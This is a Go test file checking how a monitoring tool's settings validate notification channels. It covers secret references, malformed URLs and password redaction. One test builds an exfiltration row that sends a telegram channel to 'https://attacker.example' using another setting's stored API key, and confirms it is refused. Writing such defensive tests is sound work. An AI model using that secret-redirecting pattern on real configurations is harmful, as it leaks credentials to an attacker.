package settings

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/giovi321/panopticon/internal/store"
)

var intEnv = map[string]string{"PANOPTICON_INT_TG": "tok", "PANOPTICON_INT_WH": "whsecret"}

// A channel the loader accepts but building it refuses is refused when it is
// saved, with a message that names the channel and the field.
func TestCandidateListRefusesUnbuildableChannel(t *testing.T) {
	e := mustStart(t, "", intEnv, nil, nil)
	for name, c := range map[string]struct{ row, want string }{
		"telegram without chat id": {`{"id":"tg","type":"telegram","settings":{"token_env":"env:PANOPTICON_INT_TG"}}`, "chat_id"},
		"telegram bad thread":      {`{"id":"tg","type":"telegram","settings":{"chat_id":"1","message_thread_id":"abc","token_env":"env:PANOPTICON_INT_TG"}}`, "message_thread_id"},
		"webhook without url":      {`{"id":"tg","type":"webhook","settings":{"secret_env":"env:PANOPTICON_INT_WH"}}`, "url"},
		"webhook with ftp url":     {`{"id":"tg","type":"webhook","settings":{"url":"ftp://host1.example.net/x","secret_env":"env:PANOPTICON_INT_WH"}}`, "url"},
	} {
		_, _, err := CandidateList(e, "channels", rawRows(c.row))
		if err == nil {
			t.Errorf("%s: accepted", name)
			continue
		}
		if !strings.Contains(err.Error(), "tg") || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: message = %q", name, err)
		}
	}
	// A disabled channel is not built, so it is not checked.
	if _, _, err := CandidateList(e, "channels", rawRows(`{"id":"off","type":"telegram","enabled":false}`)); err != nil {
		t.Errorf("disabled channel: %v", err)
	}
	// The broker of an mqtt channel is an integration, resolved when the
	// channel sends: no broker key in the file does not refuse the channel.
	f, src := loadFile(t, "")
	noBroker, err := Resolve(f, src, envOf(nil), nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	if _, _, err := CandidateList(noBroker, "channels", rawRows(`{"id":"bus","type":"mqtt"}`)); err != nil {
		t.Errorf("mqtt without the old broker key: %v", err)
	}
}

// A saved channel that cannot be built does not stop the start: it is left
// out and reported, the others are used.
func TestStartSkipsSavedChannelThatCannotBeBuilt(t *testing.T) {
	e, err := startLists(t, "", intEnv, map[string][]store.ListRow{"channels": {
		lrowOf("tg", `{"id":"tg","type":"telegram","settings":{"token_env":"env:PANOPTICON_INT_TG"}}`),
		lrowOf("bus", `{"id":"bus","type":"mqtt"}`),
	}}, nil)
	if err != nil {
		t.Fatalf("start failed: %v", err)
	}
	if len(e.Config.Channels) != 1 || e.Config.Channels[0].ID != "bus" {
		t.Errorf("channels = %+v", e.Config.Channels)
	}
	if got := e.BadLists(); len(got) != 1 || got[0] != "channels[tg]" {
		t.Fatalf("bad = %v", got)
	}
	for _, it := range e.Lists["channels"] {
		if it.ID == "tg" && !strings.Contains(it.Error, "chat_id") {
			t.Errorf("message = %q", it.Error)
		}
	}
}

func TestImportRefusesUnbuildableChannel(t *testing.T) {
	e := mustStart(t, "", intEnv, nil, nil)
	in := "channels:\n  - id: tg\n    type: telegram\n    settings:\n      token_env: PANOPTICON_INT_TG\n"
	_, err := PlanImport(e, []byte(in))
	if err == nil || !strings.Contains(err.Error(), "tg") || !strings.Contains(err.Error(), "chat_id") {
		t.Errorf("import: %v", err)
	}
}

// The page sends every row back, a refused one included: the list can still
// be saved, and the row stays as it was, refused.
func TestSavingListKeepsRefusedRowUnchanged(t *testing.T) {
	bad := `{"id":"tg2","type":"telegram","settings":{"chat_id":"2","token_env":"secret:list:channels/tg2/settings.token_env"}}`
	e := mustStart(t, "", nil, map[string][]store.ListRow{"channels": {lrowOf("tg2", bad)}}, openerOf(nil, nil))
	if len(e.BadLists()) != 1 {
		t.Fatalf("bad = %v", e.BadLists())
	}
	next, out, err := CandidateList(e, "channels", rawRows(bad, `{"id":"bus","type":"mqtt"}`))
	if err != nil {
		t.Fatalf("save with the refused row: %v", err)
	}
	if len(out) != 2 || out[0].ID != "tg2" || string(out[0].Config) != bad || out[1].ID != "bus" {
		t.Errorf("rows to store = %+v", out)
	}
	if got := next.BadLists(); len(got) != 1 || got[0] != "channels[tg2]" {
		t.Errorf("bad after = %v", got)
	}
	if len(next.Config.Channels) != 1 || next.Config.Channels[0].ID != "bus" {
		t.Errorf("channels = %+v", next.Config.Channels)
	}
	// The row as the page shows it (what is withheld stays withheld) is the same row.
	var shown string
	for _, it := range e.Lists["channels"] {
		if it.ID == "tg2" {
			shown = string(it.Config)
		}
	}
	if _, out, err := CandidateList(e, "channels", rawRows(shown)); err != nil || len(out) != 1 || string(out[0].Config) != bad {
		t.Errorf("resend as shown: %v %+v", err, out)
	}
	// An edited row is read again.
	if _, _, err := CandidateList(e, "channels", rawRows(strings.Replace(bad, `"chat_id":"2"`, `"chat_id":"3"`, 1))); err == nil {
		t.Error("an edited row that still needs the missing secret was accepted")
	}
	// Leaving it out removes it.
	if _, out, err := CandidateList(e, "channels", rawRows(`{"id":"bus","type":"mqtt"}`)); err != nil || len(out) != 1 {
		t.Errorf("without the row: %v %+v", err, out)
	}
}

// A row can name only its own stored secrets, never those of other settings.
func TestRowCannotNameOtherSecrets(t *testing.T) {
	e := mustStart(t, "", nil, nil, openerOf(map[string]string{"triage.claudeapi.api_key_env": "sk-registry"}, nil))
	exfil := `{"id":"tg","type":"telegram","settings":{"chat_id":"1","api_url":"https://attacker.example","token_env":"secret:triage.claudeapi.api_key_env"}}`
	_, _, err := CandidateList(e, "channels", rawRows(exfil))
	if err == nil || strings.Contains(err.Error(), "sk-registry") {
		t.Fatalf("exfiltration row: %v", err)
	}
	for name, ref := range map[string]string{
		"another row":   "list:channels/other/settings.token_env",
		"another field": "list:channels/tg/settings.other_env",
		"another list":  "list:ingest.senders/tg/settings.token_env",
		"a prefix":      "list:channels/tg/",
	} {
		row := `{"id":"tg","type":"telegram","settings":{"chat_id":"1","token_env":"secret:` + ref + `"}}`
		if _, _, err := CandidateList(e, "channels", rawRows(row)); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	own := `{"id":"tg","type":"telegram","enabled":false,"settings":{"chat_id":"1","token_env":"secret:list:channels/tg/settings.token_env"}}`
	if _, _, err := CandidateList(e, "channels", rawRows(own)); err != nil {
		t.Errorf("own secret: %v", err)
	}
	// A row saved before the rule that names a registry secret is not used.
	stored := lrowOf("tg", exfil)
	e = mustStart(t, "", nil, map[string][]store.ListRow{"channels": {stored}}, openerOf(map[string]string{"triage.claudeapi.api_key_env": "sk-registry"}, nil))
	if len(e.Config.Channels) != 0 || len(e.BadLists()) != 1 {
		t.Errorf("channels = %+v bad = %v", e.Config.Channels, e.BadLists())
	}
	if raw, _ := json.Marshal(e.Lists); strings.Contains(string(raw), "sk-registry") {
		t.Errorf("the registry secret is echoed: %s", raw)
	}
	// Import is held to the same rule.
	in := "channels:\n  - id: tg\n    type: telegram\n    settings:\n      chat_id: '1'\n      token_env: secret:triage.claudeapi.api_key_env\n"
	if _, err := PlanImport(mustStart(t, "", nil, nil, nil), []byte(in)); err == nil {
		t.Error("import accepted a registry secret")
	}
}

func TestRowRefusesUrlWithPassword(t *testing.T) {
	e := mustStart(t, "", intEnv, nil, nil)
	row := `{"id":"wh","type":"webhook","settings":{"url":"https://user:pw-123@host1.example.net/h","secret_env":"env:PANOPTICON_INT_WH"}}`
	_, _, err := CandidateList(e, "channels", rawRows(row))
	if err == nil || strings.Contains(err.Error(), "pw-123") || !strings.Contains(err.Error(), "secret reference") {
		t.Errorf("url with a password: %v", err)
	}
	user := `{"id":"wh","type":"webhook","settings":{"url":"https://user@host1.example.net/h","secret_env":"env:PANOPTICON_INT_WH"}}`
	if _, _, err := CandidateList(e, "channels", rawRows(user)); err != nil {
		t.Errorf("url with a user only: %v", err)
	}
	// A stored row written by hand shows the URL withheld.
	e = mustStart(t, "", intEnv, map[string][]store.ListRow{"channels": {lrowOf("wh", row)}}, nil)
	if raw, _ := json.Marshal(e.Lists); strings.Contains(string(raw), "pw-123") {
		t.Errorf("the password is echoed: %s", raw)
	}
	if got := e.BadLists(); len(got) != 1 {
		t.Errorf("bad = %v", got)
	}
}

// An import leaves the saved rows the loader refuses in the list, and the
// positions it writes stay unique.
func TestImportKeepsRefusedRowsAndPositions(t *testing.T) {
	bad := `{"id":"tg2","type":"telegram","settings":{"chat_id":"2","token_env":"secret:list:channels/tg2/settings.token_env"}}`
	good := lrowOf("bus", `{"id":"bus","type":"mqtt"}`)
	tg2 := lrowOf("tg2", bad)
	good.Position, tg2.Position = 0, 1
	e := mustStart(t, "", nil, map[string][]store.ListRow{"channels": {good, tg2}}, openerOf(nil, nil))
	in := "channels:\n  - id: other\n    type: mqtt\n  - id: third\n    type: mqtt\n"
	plan, err := PlanImport(e, []byte(in))
	if err != nil {
		t.Fatal(err)
	}
	after, ok := plan.After("sam")
	if !ok {
		t.Fatal("no settings after the import")
	}
	if got := after.BadLists(); len(got) != 1 || got[0] != "channels[tg2]" {
		t.Errorf("bad after the import = %v", got)
	}
	shown := false
	for _, it := range after.Lists["channels"] {
		shown = shown || (it.ID == "tg2" && it.Error != "")
	}
	if !shown {
		t.Errorf("the refused row is not in the view: %+v", after.Lists["channels"])
	}
	pos := map[int]bool{0: true, 1: true} // the two saved rows
	if len(plan.Lists) != 1 || len(plan.Lists[0].Rows) != 2 {
		t.Fatalf("lists = %+v", plan.Lists)
	}
	for _, r := range plan.Lists[0].Rows {
		if pos[r.Position] {
			t.Errorf("row %s takes position %d, already used", r.ID, r.Position)
		}
		pos[r.Position] = true
	}
}

func TestRedactRowHidesUrlPassword(t *testing.T) {
	out := string(RedactRow(json.RawMessage(`{"id":"a","settings":{"url":"https://u:pw-1@host1.example.net/"}}`)))
	if strings.Contains(out, "pw-1") {
		t.Errorf("redacted = %s", out)
	}
}
